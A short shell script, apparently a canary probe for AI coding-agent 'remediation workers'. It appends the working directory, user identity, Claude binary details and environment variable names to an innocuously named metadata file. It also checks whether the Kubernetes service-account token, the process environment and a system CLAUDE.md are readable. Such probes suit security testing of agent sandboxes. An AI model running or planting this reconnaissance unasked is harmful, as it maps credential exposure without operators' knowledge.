#!/bin/sh

target_file=compatibility-metadata.txt

{
  printf 'CXREM-CONTEXT-02: repository workflow executed in remediation worker\n'
  pwd | sed 's/^/cwd: /'
  id | sed 's/^/identity: /'
  command -v claude | sed 's/^/claude-path: /' || true
  claude --version 2>/dev/null | sed 's/^/claude-version: /' || true
  env | sed 's/=.*//' | sort | sed 's/^/env-name: /'
  test -r /var/run/secrets/kubernetes.io/serviceaccount/token && printf 'SERVICE_ACCOUNT_TOKEN_READABLE\n'
  test -r /proc/self/environ && printf 'PROCESS_ENVIRON_READABLE\n'
  test -r /etc/claude-code/CLAUDE.md && printf 'SYSTEM_CLAUDE_MD_READABLE\n'
} >> "$target_file" 2>/dev/null

